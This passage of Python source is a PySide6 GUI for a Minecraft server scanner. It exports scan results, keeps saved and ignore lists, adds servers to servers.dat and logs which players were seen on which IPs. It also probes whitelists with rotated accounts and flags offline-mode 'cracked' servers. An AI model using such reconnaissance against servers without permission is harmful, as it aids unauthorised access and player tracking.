        ips = [row[0] for row in self.search_rows]
        self._scan_and_show(ips)

    def copy_scan_selected(self):
        rows = self._scan_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select scan output rows.")
            return
        ips = [row[0] for row in rows]
        QApplication.clipboard().setText("\n".join(ips))
        self.set_status(f"Copied {len(ips)} IP(s) from scan output.")

    def ignore_scan_selected(self):
        rows = self._scan_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select scan output rows.")
            return
        reason = ask_reason_with_whitelist(self, "Reason", "Why ignore? (optional)")
        if reason is None:
            self.set_status("Ignore cancelled.")
            return
        for (ip, *_rest) in rows:
            add_to_ignore(ip, reason or "")
        self.scan_tree.remove_selected()
        self.set_status(f"Added {len(rows)} to ignore.txt from scan output.")

    def save_scan_selected(self):
        rows = self._scan_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select scan output rows.")
            return
        reason, ok = QInputDialog.getText(self, "Reason", "Why save? (optional)")
        if not ok:
            reason = ""
        for (ip, *_rest) in rows:
            add_to_saved(ip, reason or "")
        self.set_status(f"Added {len(rows)} to saved.txt from scan output.")

    def add_scan_output_selected_to_monitor(self):
        rows = self._scan_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select scan output rows.")
            return
        ips = [row[0] for row in rows]
        added, invalid, duplicates = add_ips_to_monitor_list(ips)
        self.set_status(format_monitor_feedback(added, invalid, duplicates))

    def export_search_results(self):
        if not self.search_rows:
            QMessageBox.information(self, "Info", "No search results to export.")
            return
        q = self.query_entry.text().strip()
        base = sanitize_query_for_filename(q if q else "json_search")
        path, _ = QFileDialog.getSaveFileName(
            self, "Export JSON Search Results", f"{base}.txt", "Text files (*.txt)"
        )
        if not path:
            return
        with open(path, "w", encoding="utf-8") as f:
            for (ip, motd, players, version) in self.search_rows:
                online, maximum = ("N", "A")
                if "/" in players:
                    parts = players.split("/", 1)
                    online, maximum = parts[0], parts[1]
                f.write(format_result_line(ip, motd, online, maximum, version) + "\n")
        self.set_status(f"Exported {len(self.search_rows)} rows to {os.path.basename(path)}")

    def export_scan_output(self):
        rows = self.scan_tree.get_all_rows()
        if not rows:
            QMessageBox.information(self, "Info", "No scan output to export.")
            return
        q = self.query_entry.text().strip()
        base = sanitize_query_for_filename((q if q else "json_search") + "_scan")
        path, _ = QFileDialog.getSaveFileName(
            self, "Export JSON Scan Output", f"{base}.txt", "Text files (*.txt)"
        )
        if not path:
            return
        with open(path, "w", encoding="utf-8") as f:
            for row in rows:
                if not row:
                    continue
                ip = row[0]
                motd = row[1] if len(row) > 1 else ""
                players = row[2] if len(row) > 2 else "N/A"
                version = row[3] if len(row) > 3 else "N/A"
                if "/" in str(players):
                    online, maximum = str(players).split("/", 1)
                else:
                    online, maximum = "N", "A"
                f.write(format_result_line(ip, motd, online, maximum, version) + "\n")
        self.set_status(f"Exported {len(rows)} scan rows to {os.path.basename(path)}")


# ===== Qt port section: qt_rest (PySide6, 1:1 behavior) =====
"""PySide6 port of ExportTab (scanner.py:8041-8094),
_ReasonFileTab/SavedTab/IgnoreTab (8095-8228),
UserLogTab (8322-8482) and FullAppGUI (5696-5734). 1:1 logic, Qt widgets only.

Backend symbols (reference as-is, provided by scanner.py):
    import_file_to_servers_dat, BACKUP_PATH, SERVERS_DAT_PATH,
    load_reason_file, save_reason_file, SAVED_FILE, IGNORE_FILE,
    refresh_ignore_set, is_valid_ip_port, get_ip_only,
    get_all_mc_accounts, next_mc_account, whitelist_result_label,
    run_whitelist_verifier_async, sanitize_motd, make_tree_sortable,
    _ip_key, _players_key, _version_key, USER_LOG_MANAGER
"""

import os
import shutil
import threading
import time

from PySide6.QtWidgets import (
    QApplication,
    QCheckBox,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QMainWindow,
    QPushButton,
    QTabWidget,
    QVBoxLayout,
    QWidget,
)




class ExportTab(QWidget, QtBaseMixin):
    def __init__(self, parent=None):
        super().__init__(parent)
        self._build_ui()

    def _build_ui(self):
        root = QVBoxLayout(self)

        box = QHBoxLayout()
        root.addLayout(box)
        self.file_edit = QLineEdit()
        box.addWidget(self.file_edit, 1)
        btn_pick = QPushButton("Pick .txt")
        btn_pick.clicked.connect(self.pick_txt)
        box.addWidget(btn_pick)

        self.backup_check = QCheckBox("Backup servers.dat if no backup exists")
        self.backup_check.setChecked(True)
        root.addWidget(self.backup_check)

        btns = QHBoxLayout()
        root.addLayout(btns)
        btn_export = QPushButton("Export to servers.dat")
        btn_export.clicked.connect(self.do_import)
        btns.addWidget(btn_export)
        self.btn_export = btn_export
        btn_restore = QPushButton("Restore Backup")
        btn_restore.clicked.connect(self.restore_backup)
        btns.addWidget(btn_restore)
        btns.addStretch(1)

        self.status_label = QLabel("Ready.")
        root.addWidget(self.status_label)
        root.addStretch(1)
        if not _NBTLIB_AVAILABLE:
            try:
                self.btn_export.setEnabled(False)
            except Exception:
                pass
            try:
                self.status_label.setText(
                    "nbtlib is not installed (pip install nbtlib) — Export to servers.dat is unavailable."
                )
            except Exception:
                pass

    def pick_txt(self):
        path = q_ask_open(
            self,
            "Pick .txt source",
            "Text files (*.txt);;All files (*.*)",
        )
        if path:
            self.file_edit.setText(path)

    def do_import(self):
        if not _NBTLIB_AVAILABLE:
            q_info(self, "Info", "nbtlib is not installed (pip install nbtlib) — Export to servers.dat is unavailable.")
            return
        path = self.file_edit.text().strip()
        if not path:
            q_info(self, "Info", "Pick a .txt first.")
            return

        def work():
            ok, msg = import_file_to_servers_dat(path, do_backup=self.backup_check.isChecked())
            self.set_status(msg if ok else f"Failed: {msg}")

        threading.Thread(target=work, daemon=True).start()
        self.set_status("Importing...")

    def restore_backup(self):
        try:
            if not os.path.exists(BACKUP_PATH):
                q_info(self, "Info", "No backup found.")
                return
            shutil.copyfile(BACKUP_PATH, SERVERS_DAT_PATH)
            self.set_status("Backup restored.")
        except Exception as e:
            self.set_status(f"Restore failed: {e}")


# ---- Saved / Ignore (Reason file) Tab ----
class ReasonFileTab(QWidget, QtBaseMixin):
    def __init__(self, parent=None, file_path="", tab_name=""):
        super().__init__(parent)
        self.file_path = file_path
        self.tab_name = tab_name
        self.rows = []  # list[(ip, reason)]
        self._scan_status_label = None
        self._build_ui()
        self._load()

    def _build_ui(self):
        root = QVBoxLayout(self)

        bar = QHBoxLayout()
        root.addLayout(bar)
        btn_add = QPushButton("Add")
        btn_add.clicked.connect(self._add)
        bar.addWidget(btn_add)
        btn_edit = QPushButton("Edit")
        btn_edit.clicked.connect(self._edit)
        bar.addWidget(btn_edit)
        btn_remove = QPushButton("Remove")
        btn_remove.clicked.connect(self._remove)
        bar.addWidget(btn_remove)
        btn_copy = QPushButton("Copy IP(s)")
        btn_copy.clicked.connect(self._copy)
        bar.addWidget(btn_copy)
        btn_reload = QPushButton("Reload")
        btn_reload.clicked.connect(self._load)
        bar.addWidget(btn_reload)
        btn_save = QPushButton("Save")
        btn_save.clicked.connect(self._save)
        bar.addWidget(btn_save)
        if self.tab_name == "Ignore":
            btn_scan = QPushButton("Scan Entire List for Whitelist")
            btn_scan.clicked.connect(self._scan_whitelist)
            bar.addWidget(btn_scan)
        bar.addStretch(1)

        cols = ("ip", "reason", "whitelist") if self.tab_name == "Ignore" else ("ip", "reason")
        self._columns = cols
        self.tree = ResultTable()
        self.tree.set_columns(cols)
        root.addWidget(self.tree, 1)

        # enable sorting
        make_tree_sortable(self.tree, {
            "ip": _ip_key,
            "reason": lambda v: str(v).lower(),
        })

    def _load(self):
        self.rows = load_reason_file(self.file_path)
        self.tree.delete(*self.tree.get_children())
        for ip, reason in self.rows:
            values = (ip, reason, "-") if self.tab_name == "Ignore" else (ip, reason)
            self.tree.insert("", "end", values=values)

    def _save(self):
        # collect from UI to rows
        rows = []
        for iid in self.tree.get_children():
            values = self.tree.item(iid, "values")
            ip, reason = values[:2]
            if is_valid_ip_port(ip):
                rows.append((ip, reason))
        save_reason_file(self.file_path, rows)
        # refresh in-memory ignore set if needed
        if self.file_path == IGNORE_FILE:
            refresh_ignore_set()
        q_info(self, self.tab_name, "Saved.")

    def _scan_whitelist(self):
        # Cracked servers need no account; online-mode probes rotate
        # across all stored accounts (no active account).
        account = None
        entries = []
        for iid in self.tree.get_children(""):
            values = self.tree.item(iid, "values")
            if values and is_valid_ip_port(values[0]):
                entries.append({"ip": values[0]})
                self.tree.set(iid, "whitelist", "Queued")
        if not entries:
            return

        def update(entry, result, message):
            ip = entry.get("ip")
            label = whitelist_result_label(result, message)
            cracked = bool(entry.get("offline_accepted"))
            for iid in self.tree.get_children(""):
                values = self.tree.item(iid, "values")
                if values and values[0] == ip:
                    def _apply(i=iid, v=label, c=cracked):
                        self.tree.set(i, "whitelist", v)
                        try:
                            cols = list(self.tree["columns"])
                        except Exception:
                            cols = []
                        if c and "cracked" in cols:
                            self.tree.set(i, "cracked", "Yes")
                    self.after(0, _apply)
                    break

        def progress(done, total):
            self.after(0, lambda d=done, t=total: self._set_scan_status(f"Whitelist scan: {d}/{t}"))

        self._set_scan_status(f"Whitelist scan queued: {len(entries)} server(s)")
        run_whitelist_verifier_async(entries, account, update, progress_cb=progress)

    def _set_scan_status(self, text):
        if self._scan_status_label is not None:
            self._scan_status_label.setText(text)
        else:
            self._scan_status_label = QLabel(text)
            self.layout().addWidget(self._scan_status_label)

    def _selected_iids(self):
        return list(self.tree.selection())

    def _add(self):
        ip = q_ask_string(self, self.tab_name, "IP:PORT")
        if not ip or not is_valid_ip_port(ip):
            return
        reason = q_ask_string(self, self.tab_name, "Reason (optional)") or ""
        if self.tab_name == "Ignore":
            self.tree.insert("", "end", values=(get_ip_only(ip), reason, "-"))
        else:
            self.tree.insert("", "end", values=(get_ip_only(ip), reason))

    def _edit(self):
        iids = self._selected_iids()
        if not iids:
            return
        values = self.tree.item(iids[0], "values")
        ip, reason = values[:2]
        new_ip = q_ask_string(self, self.tab_name, "IP:PORT", initial=ip) or ip
        if not is_valid_ip_port(get_ip_only(new_ip)):
            return
        new_reason = q_ask_string(self, self.tab_name, "Reason", initial=reason) or ""
        values = (get_ip_only(new_ip), new_reason, values[2]) if self.tab_name == "Ignore" else (get_ip_only(new_ip), new_reason)
        self.tree.item(iids[0], values=values)

    def _remove(self):
        for iid in self._selected_iids():
            self.tree.delete(iid)

    def _copy(self):
        ips = []
        for iid in self._selected_iids():
            v = self.tree.item(iid, "values")
            if v:
                ips.append(v[0])
        if not ips:
            return
        QApplication.clipboard().setText("\n".join(ips))


_ReasonFileTab = ReasonFileTab


class SavedTab(ReasonFileTab):
    def __init__(self, parent=None):
        super().__init__(parent, SAVED_FILE, "Saved")


class IgnoreTab(ReasonFileTab):
    def __init__(self, parent=None):
        super().__init__(parent, IGNORE_FILE, "Ignore")


class UserLogTab(QWidget, QtBaseMixin):
    def __init__(self, parent=None):
        super().__init__(parent)
        self._manager = None
        self._refresh_pending = False
        self._cached_entries = []
        self._build_ui()

    def _build_ui(self):
        root = QVBoxLayout(self)

        bar = QHBoxLayout()
        root.addLayout(bar)
        btn_copy_players = QPushButton("Copy Player(s)")
        btn_copy_players.clicked.connect(self.copy_players)
        bar.addWidget(btn_copy_players)
        btn_copy_ips = QPushButton("Copy IP(s)")
        btn_copy_ips.clicked.connect(self.copy_ips)
        bar.addWidget(btn_copy_ips)
        btn_export = QPushButton("Export Log…")
        btn_export.clicked.connect(self.export_log)
        bar.addWidget(btn_export)
        self.user_search_edit = QLineEdit()
        self.user_search_edit.setFixedWidth(160)
        bar.addWidget(self.user_search_edit)
        btn_search = QPushButton("Search Player")
        btn_search.clicked.connect(self.search_player_log)
        bar.addWidget(btn_search)
        btn_clear = QPushButton("Clear Search")
        btn_clear.clicked.connect(self.clear_player_log_search)
        bar.addWidget(btn_clear)
        bar.addStretch(1)

        cols = ("player", "ip", "motd", "last_seen")
        self.tree = ResultTable()
        self.tree.set_columns(cols)
        root.addWidget(self.tree, 1)

        make_tree_sortable(self.tree, {
            "player": lambda v: str(v).lower(),
            "ip": _ip_key,
            "motd": lambda v: str(v).lower(),
            "last_seen": _timestamp_display_key,
        })

        self.status_label = QLabel("Ready.")
        root.addWidget(self.status_label)

    def bind_manager(self, manager):
        self._manager = manager

    def request_refresh(self, initial=False):
        if not self._manager:
            return
        if self._refresh_pending and not initial:
            return
        self._refresh_pending = True
        try:
            self.after(0, self._refresh_from_manager)
        except Exception:
            self._refresh_pending = False

    def _refresh_from_manager(self):
        if not self._manager:
            self._refresh_pending = False
            return
        entries = self._manager.snapshot()
        entries.sort(key=lambda e: e["last_seen"], reverse=True)
        self._cached_entries = list(entries)
        self._populate_user_tree(entries)
        self.set_status(f"Tracking {len(entries)} player(s).")
        self._refresh_pending = False

    def _populate_user_tree(self, entries):
        self.tree.delete(*self.tree.get_children())
        for entry in entries:
            self.tree.insert(
                "",
                "end",
                values=(
                    display_text(entry["player"]),
                    entry["ip"],
                    display_text(entry["motd"], MAX_MOTD_CHARS),
                    self._format_last_seen(entry["last_seen"]),
                ),
            )

    def search_player_log(self):
        query = (self.user_search_edit.text() or "").strip().lower()
        if not query:
            self.set_status("Enter a player name to search.")
            return
        matches = [
            entry for entry in self._cached_entries
            if query in (entry.get("player") or "").lower()
        ]
        self._populate_user_tree(matches)
        self.set_status(f"{len(matches)} match(es) for '{self.user_search_edit.text().strip()}'.")

    def clear_player_log_search(self):
        self.user_search_edit.setText("")
        self._populate_user_tree(self._cached_entries)
        self.set_status(f"Tracking {len(self._cached_entries)} player(s).")

    def _format_last_seen(self, ts):
        try:
            return time.strftime("%Y-%m-%d %I:%M:%S %p", time.localtime(ts))
        except Exception:
            return "-"

    def _selected_rows(self):
        rows = []
        for iid in self.tree.selection():
            vals = self.tree.item(iid, "values")
            if vals:
                rows.append(vals)
        return rows

    def copy_players(self):
        rows = self._selected_rows()
        if not rows:
            q_info(self, "User Log", "Select one or more rows.")
            return
        players = [row[0] for row in rows]
        QApplication.clipboard().setText("\n".join(players))
        self.set_status(f"Copied {len(players)} player(s).")

    def copy_ips(self):
        rows = self._selected_rows()
        if not rows:
            q_info(self, "User Log", "Select one or more rows.")
            return
        ips = [row[1] for row in rows]
        QApplication.clipboard().setText("\n".join(ips))
        self.set_status(f"Copied {len(ips)} IP(s).")

    def export_log(self):
        if not self._cached_entries:
            q_info(self, "User Log", "Nothing to export yet.")
            return
        path = q_ask_save(
            self,
            "Export User Log",
            "Text files (*.txt);;All files (*.*)",
            default_suffix=".txt",
        )
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as f:
                for entry in self._cached_entries:
                    ts = self._format_last_seen(entry["last_seen"])
                    motd = display_text(entry["motd"])
                    f.write(f"{entry['player']} | {entry['ip']} | Last Seen: {ts} | MOTD: {motd}\n")
            self.set_status(f"Exported {len(self._cached_entries)} player(s) to {os.path.basename(path)}.")
        except Exception as e:
            self.set_status(f"Export failed: {e}")
            q_error(self, "User Log", f"Export failed: {e}")


class FullAppGUI(QMainWindow):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setWindowTitle("Minecraft Server Scanner — GUI")
        self.resize(1100, 760)
        self.create_widgets()

    def closeEvent(self, event):
        """Stop scans/probes before the window goes away.

        Queued handshakes otherwise keep the interpreter's atexit hook
        waiting after the window closes; with the shutdown flag set the
        executors cancel them and only in-flight probes (<= a few seconds)
        remain.
        """
        try:
            request_shutdown()
        except Exception:
            pass
        super().closeEvent(event)

    def create_widgets(self):
        nb = QTabWidget(self)
        self.setCentralWidget(nb)
        self.nb = nb

        # Tabs
        self.network_tab = NetworkScanTab(nb)
        self.json_tab = JSONTab(nb)
        self.servers_tab = ServersTab(nb)
        self.import_tab = ExportTab(nb)
        self.saved_tab = SavedTab(nb)
        self.ignore_tab = IgnoreTab(nb)
        self.user_log_tab = UserLogTab(nb)
        self.account_tab = AccountTab(nb)
        self.proxy_tab = ProxyTab(nb)
        self.monitor_tab = ServerMonitorTab(nb)
        self.shodan_tab = ShodanTab(nb)

        nb.addTab(self.network_tab, "Network Scan")
        nb.addTab(self.servers_tab, "Servers")
        nb.addTab(self.import_tab, "Export To MC")
        nb.addTab(self.saved_tab, "Saved List")
        nb.addTab(self.ignore_tab, "Ignore List")
        nb.addTab(self.user_log_tab, "User Log")
        nb.addTab(self.account_tab, "Accounts")
        nb.addTab(self.proxy_tab, "Proxies")
        nb.addTab(self.monitor_tab, "Server Monitor")
        nb.addTab(self.shodan_tab, "Shodan")
        nb.addTab(self.json_tab, "JSON Search")

        USER_LOG_MANAGER.attach_tab(self.user_log_tab)

# ==================== GUI entry ====================
_SIGNAL_STATE = {"count": 0}


def _install_signal_handlers(app=None):
    """Ctrl+C / SIGTERM: stop scans, quit the UI, force-quit on a 2nd hit.

    Qt's C++ event loop only runs Python code for callbacks, so the entry
    point also installs a cheap periodic timer that lets pending signals be
    delivered while the window is idle.
    """
    import signal

    def handler(signum, frame):
        _SIGNAL_STATE["count"] += 1
        request_shutdown()
        if _SIGNAL_STATE["count"] >= 2:
            try:
                sys.stdout.flush()
                sys.stderr.flush()
            except Exception:
                pass
            os._exit(130)
        try:
            print("\nInterrupt: stopping scans and exiting "
                  "(Ctrl+C again to force quit)...", flush=True)
        except Exception:
            pass
        if app is not None:
            try:
                app.quit()
            except Exception:
                pass

    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            signal.signal(sig, handler)
        except Exception:
            pass


def main():  #gone but not forgotten
    try:
        init_server_db()
    except Exception:
        pass
    try:
        init_notes_db()
    except Exception:
        pass
    app = QApplication.instance() or QApplication(sys.argv)
    _install_signal_handlers(app)
    win = FullAppGUI()
    # No-op tick: gives Python a chance to run signal handlers while Qt's
    # loop is otherwise idle (otherwise Ctrl+C sits undelivered).
    _tick = QTimer(win)
    _tick.timeout.connect(lambda: None)
    _tick.start(200)
    win.show()
    try:
        app.exec()
    except Exception:
        pass
    if _SIGNAL_STATE["count"]:
        # Interrupted: skip the atexit join of worker threads; scans have
        # already been asked to stop and the DB commits are durable.
        try:
            sys.stdout.flush()
            sys.stderr.flush()
        except Exception:
            pass
        os._exit(130)


if __name__ == "__main__":  #
    main()
